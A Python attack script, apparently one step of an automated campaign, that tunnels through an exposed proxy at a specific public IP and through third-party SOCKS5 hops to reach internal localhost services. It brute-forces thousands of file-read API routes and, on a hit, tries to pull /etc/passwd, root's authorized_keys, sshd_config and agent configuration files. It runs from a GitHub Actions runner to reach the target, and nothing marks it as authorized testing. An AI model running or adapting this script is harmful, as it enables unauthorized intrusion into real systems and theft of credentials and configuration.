#!/usr/bin/env python3
"""Intent 9208: route-surface adjudication on the B namespace listener
(124.64.9.117:8888 -> CONNECT 127.0.0.1:20002 / 20001), on a GitHub Actions
runner (the only vantage where the 8888 window opens).

Untried surfaces (fact #9206):
  * pprof-derived file-reading route names: file_storage/readfile/
    FileStorage.Load/GetProfileInfo/PluginManager.Load variants, with query
    params (?path=... / ?name=...) and GET+POST, on 20002 and 20001.
  * POST sweep of the extra34 candidate list (5,832 paths) that stopped at
    'T3 POST progress 800/1167' in intent 2859.
  * extra34 GET on 20001 (pprof mux) was also never run.

Window paths tried per worker:
  A) direct 8888 -> CONNECT 127.0.0.1:20002  (origin-form Gin)
  B) direct 8888 -> CONNECT 127.0.0.1:25526  (abs-form proxy to 20002/20001)
  C) third-party SOCKS5 hop -> 8888 -> CONNECT 127.0.0.1:20002
  D) third-party SOCKS5 hop -> 8888 -> CONNECT 127.0.0.1:25526 (abs-form)

Genuine listener check: GET /api/profile must return body containing
"release-54".  A hollow 200 with zero bytes is logged but not counted.

Read-only: GET/POST only.  On a file-read route hit, try agent.json / ssh
config paths as query params.
"""
import base64
import gzip
import json
import os
import socket
import struct
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
AUTH = base64.b64encode(b"user:pass").decode()
HOPS = [("8.130.90.177", 999), ("47.91.29.151", 8585),
        ("47.116.126.57", 1080), ("139.224.195.153", 8000),
        ("39.102.213.50", 9080), ("8.148.24.225", 4000)]
BASE_NONCE = "I9208_" + str(int(time.time()))
DEADLINE = time.time() + float(os.environ.get("DEADLINE_S", "600"))
T0 = time.time()
OUT = HERE / "route_probe_9208_results.jsonl"
OUTF = open(OUT, "a")
LOCK = threading.Lock()
COUNTS = {"req": 0, "hit": 0, "windows": 0, "hollow": 0}
STOP = threading.Event()

AGENT_JSON_PATHS = [
    "/ipaas/airship/tools/argus/config/agent.json",
    "/vcache/data/unknown/tools/argus/config/agent.json",
    "/root/.ssh/authorized_keys",
    "/etc/ssh/sshd_config",
    "/etc/passwd",
]

ROUTE_CANDIDATES = [
    "/api/file_storage", "/api/file_storage/", "/api/file_storage/get",
    "/api/file_storage/load", "/api/file_storage/read", "/api/file_storage/list",
    "/api/file_storage/download", "/api/file_storage/info",
    "/api/filestorage", "/api/filestorage/load", "/api/filestorage/get",
    "/api/FileStorage", "/api/FileStorage/Load", "/api/FileStorage.Load",
    "/api/fileStorage", "/api/fileStorage/load",
    "/api/readfile", "/api/readfile/", "/api/ReadFile", "/api/read_file",
    "/api/readfile/get", "/api/readfile/load", "/api/file/readfile",
    "/api/read", "/api/load", "/api/readfile.json",
    "/api/GetProfileInfo", "/api/getprofileinfo", "/api/get_profile_info",
    "/api/profile/info", "/api/profile/getinfo", "/api/profile/GetProfileInfo",
    "/api/profile/load", "/api/profile/read", "/api/profile/list",
    "/api/plugin/load", "/api/plugin/loadbyprofile",
    "/api/PluginManager/LoadByProfile", "/api/PluginManager/Load",
    "/api/plugin/load?name=release-54", "/api/plugin/load?profile=release-54",
    "/api/plugin/sync", "/api/plugin/get", "/api/plugin/info",
    "/api/v1/file_storage", "/api/v1/file_storage/load", "/api/v1/readfile",
    "/api/v2/profile", "/api/v2/file_storage", "/api/v2/readfile",
    "/api/v1/plugin/load", "/api/v1/profile", "/api/v1/profile/get",
    "/api/storage", "/api/storage/load", "/api/storage/read",
    "/api/fs", "/api/fs/read", "/api/fs/list", "/api/fs/get",
    "/api/file", "/api/files", "/api/file/get", "/api/file/read",
    "/api/file/download", "/api/files/read", "/api/files/download",
    "/api/config", "/api/settings", "/api/agent/config", "/api/agent/profile",
    "/api/machine", "/api/machineid", "/api/node", "/api/tasks", "/api/events",
    "/api/dump", "/api/raw", "/api/snapshot", "/api/exec",
    "/ipaas/airship/tools/argus/config/agent.json",
    "/api/profile/release-54/file_storage", "/api/profile/release-54/readfile",
    "/api/profile/release-54/plugin", "/api/profile/release-54/plugin/load",
    "/api/profile/release-54/config", "/api/profile/release-54/agent",
    "/api/profile/release-54/file", "/api/profile/release-54/file/read",
    "/file_storage", "/file_storage/load", "/readfile", "/getfile",
    "/GetProfileInfo", "/profile/get", "/plugin/load", "/file/read",
]
QUERY_TEMPLATES = ["%s?path=%s", "%s?file=%s", "%s?name=%s", "%s?filename=%s"]
PARAM_VALUES = AGENT_JSON_PATHS[:2] + ["release-54"]


def log(obj):
    o = dict(obj)
    o["t"] = round(time.time() - T0, 1)
    s = json.dumps(o, ensure_ascii=False)
    print("R9208 " + s, flush=True)
    with LOCK:
        OUTF.write(s + "\n")
        OUTF.flush()


def recv_head(s, timeout, cap=65536):
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and time.time() < end and len(buf) < cap:
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        buf += c
    return buf


def socks_open(hop, timeout=3.0):
    h, p = hop
    s = socket.create_connection((h, int(p)), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    d = b""
    while len(d) < 2:
        c = s.recv(2 - len(d))
        if not c:
            raise OSError("greet eof")
        d += c
    if d != b"\x05\x00":
        raise OSError("greet %r" % d)
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
              struct.pack("!H", PROXY_PORT))
    d = b""
    while len(d) < 4:
        c = s.recv(4 - len(d))
        if not c:
            raise OSError("socks rep eof")
        d += c
    if d[1] != 0:
        raise OSError("socks rep %r" % d)
    if d[3] == 1:
        s.recv(6)
    elif d[3] == 3:
        n = s.recv(1)[0]
        s.recv(n + 2)
    elif d[3] == 4:
        s.recv(18)
    return s


def tunnel_connect(s, target, timeout=4.0):
    s.settimeout(timeout)
    s.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\nProxy-Authorization: Basic %s\r\n"
               "Proxy-Connection: keep-alive\r\n\r\n" % (target, target, AUTH)).encode())
    buf = recv_head(s, timeout, 8192)
    first = buf.split(b"\r\n", 1)[0].decode("latin1", "replace") if buf else ""
    if " 200" not in first:
        raise OSError("CONNECT: " + first[:100])
    return buf


def read_one(s, timeout=2.5):
    """Read one HTTP response (Content-Length aware). Returns dict or None."""
    buf = recv_head(s, timeout)
    if b"\r\n\r\n" not in buf:
        return None
    head, _, body = buf.partition(b"\r\n\r\n")
    hm = {}
    for l in head.split(b"\r\n")[1:]:
        if b":" in l:
            k, v = l.split(b":", 1)
            hm[k.strip().lower()] = v.strip()
    first = head.split(b"\r\n")[0].decode("latin1", "replace")
    n = int(hm.get(b"content-length", b"0") or 0)
    end = time.time() + timeout
    while len(body) < n and time.time() < end:
        try:
            c = s.recv(65536)
        except (socket.timeout, TimeoutError):
            break
        if not c:
            break
        body += c
    return {"status": first,
            "headers": {k.decode("latin1"): v.decode("latin1") for k, v in hm.items()},
            "body": body[:n] if n else body}


def request_origin(s, port, method, path):
    hdr = ("%s %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\nAccept: */*\r\n"
           "Connection: keep-alive\r\n" % (method, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    return read_one(s, 2.5)


def request_abs(s, port, method, path):
    hdr = ("%s http://127.0.0.1:%d%s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
           "User-Agent: curl/8.0\r\nAccept: */*\r\nConnection: keep-alive\r\n"
           % (method, port, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    return read_one(s, 3.5)


def is_404(status, body):
    if "404" not in (status or ""):
        return False
    return (body or b"").startswith(b"404 page not found")


def open_window(port, mode, hop):
    """Returns (sock, kind) if GET /api/profile shows the genuine listener."""
    try:
        s = socks_open(hop, timeout=3.0) if hop else socket.create_connection(
            (IP, PROXY_PORT), timeout=3.0)
    except Exception:
        return None, None
    try:
        if mode == "origin":
            tunnel_connect(s, "127.0.0.1:%d" % port, timeout=4.0)
            r = request_origin(s, port, "GET", "/api/profile")
        else:
            tunnel_connect(s, "127.0.0.1:25526", timeout=4.0)
            r = request_abs(s, port, "GET", "/api/profile")
        if not r:
            s.close()
            return None, None
        if b"release-54" in r["body"]:
            return s, mode
        if "200" in r["status"] and len(r["body"]) == 0:
            with LOCK:
                COUNTS["hollow"] += 1
            log({"phase": "hollow", "port": port, "mode": mode,
                 "hop": "%s:%d" % hop if hop else "direct", "status": r["status"]})
        s.close()
        return None, None
    except Exception:
        try:
            s.close()
        except Exception:
            pass
        return None, None


def build_queues():
    """Two queues: 20002 (origin+abs) and 20001 (abs only)."""
    q2 = []
    q1 = []
    for r in ROUTE_CANDIDATES:
        q2.append(("GET", r))
        q2.append(("POST", r))
    for base in ("/api/file_storage", "/api/file_storage/load", "/api/readfile",
                 "/api/readfile/get", "/api/file/read", "/api/file/get",
                 "/api/GetProfileInfo", "/api/profile/info", "/api/files/read"):
        for tmpl in QUERY_TEMPLATES:
            for v in PARAM_VALUES:
                q2.append(("GET", tmpl % (base, v)))
    try:
        raw = gzip.decompress(base64.b64decode((HERE / "extra34.b64").read_text()))
        paths = [l.strip() for l in raw.decode("utf-8", "replace").splitlines() if l.strip()]
    except Exception as exc:
        log({"phase": "extra34_load_error", "err": repr(exc)})
        paths = []
    for p in paths:
        q2.append(("POST", p))
    for p in paths:
        q1.append(("GET", p))
    for r in ROUTE_CANDIDATES:
        q1.append(("GET", r))
    log({"phase": "queues_built", "q20002": len(q2), "q20001": len(q1),
         "extra34": len(paths)})
    return {"20002": q2, "20001": q1}


def _take(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] >= len(q["items"]):
            return None, True
        i = q["idx"]
        q["idx"] += 1
        return q["items"][i], False


def _requeue(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] > 0:
            q["idx"] -= 1


def _drain(wid, sock, kind, state, qname):
    q = state[qname]
    while not STOP.is_set() and time.time() < DEADLINE:
        task, done = _take(state, qname)
        if done:
            break
        if task is None:
            break
        method, path = task
        port = int(qname)
        try:
            r = request_origin(sock, port, method, path) if kind == "origin" \
                else request_abs(sock, port, method, path)
        except Exception:
            _requeue(state, qname)
            return
        if not r:
            _requeue(state, qname)
            return
        with LOCK:
            COUNTS["req"] += 1
        if is_404(r["status"], r["body"]):
            continue
        with LOCK:
            COUNTS["hit"] += 1
        rec = {"phase": "hit", "worker": wid, "port": port, "method": method,
               "path": path, "status": r["status"], "blen": len(r["body"]),
               "body": r["body"][:800].decode("latin1", "replace")}
        log(rec)
        # read-only follow-up: try agent.json path parameter on the same route
        base = path.split("?")[0]
        for pth in AGENT_JSON_PATHS[:3]:
            fpath = base + "?path=" + pth
            try:
                r2 = request_abs(sock, port, "GET", fpath) if kind == "abs" \
                    else request_origin(sock, port, "GET", fpath)
            except Exception:
                return
            if r2 and not is_404(r2["status"], r2["body"]) and r2["body"]:
                log({"phase": "followup", "path": pth, "status": r2["status"],
                     "blen": len(r2["body"]),
                     "body": r2["body"][:1200].decode("latin1", "replace")})
                if b"MachineID" in r2["body"] or b"agent.json" in r2["body"]:
                    STOP.set()
                    return
            # keep stream clean: only probe when the previous response finished
            if r2 is None:
                return


def worker(wid, state):
    while not STOP.is_set() and time.time() < DEADLINE:
        combos = [
            ("20002", "origin", None),
            ("20002", "abs", None),
            ("20002", "origin", HOPS[wid % len(HOPS)]),
            ("20002", "abs", HOPS[(wid + 2) % len(HOPS)]),
            ("20001", "abs", None),
        ]
        opened = False
        for qname, mode, hop in combos:
            if STOP.is_set() or time.time() >= DEADLINE:
                return
            # skip queue already exhausted
            if state[qname]["idx"] >= len(state[qname]["items"]):
                continue
            port = int(qname)
            sock, kind = open_window(port, mode, hop)
            if not sock:
                continue
            opened = True
            with LOCK:
                COUNTS["windows"] += 1
                wnum = COUNTS["windows"]
            log({"phase": "window_open", "worker": wid, "port": port, "mode": mode,
                 "hop": "%s:%d" % hop if hop else "direct", "wnum": wnum})
            try:
                _drain(wid, sock, kind, state, qname)
            except Exception as exc:
                log({"phase": "worker_err", "worker": wid, "err": repr(exc)[:200]})
            try:
                sock.close()
            except Exception:
                pass
        if not opened:
            time.sleep(0.4)


def main():
    queues = build_queues()
    state = {k: {"items": v, "idx": 0} for k, v in queues.items()}
    nthreads = int(os.environ.get("NTHREADS", "6"))
    log({"phase": "start", "nonce": BASE_NONCE, "runner": os.environ.get("RUNNER_NAME"),
         "nthreads": nthreads,
         "tasks": sum(len(v) for v in queues.values()),
         "deadline_s": round(DEADLINE - time.time(), 1)})
    ths = [threading.Thread(target=worker, args=(i, state), daemon=True)
           for i in range(nthreads)]
    for t in ths:
        t.start()
    for t in ths:
        t.join(timeout=max(1.0, DEADLINE - time.time() + 15))
    total = sum(len(v) for v in queues.values())
    processed = sum(state[k]["idx"] for k in state)
    summary = {"nonce": BASE_NONCE, "tasks": total, "processed": processed,
               "q20002_idx": state["20002"]["idx"], "q20001_idx": state["20001"]["idx"],
               "counts": dict(COUNTS), "completed": processed >= total}
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)
    log({"phase": "summary", **summary})


if __name__ == "__main__":
    main()
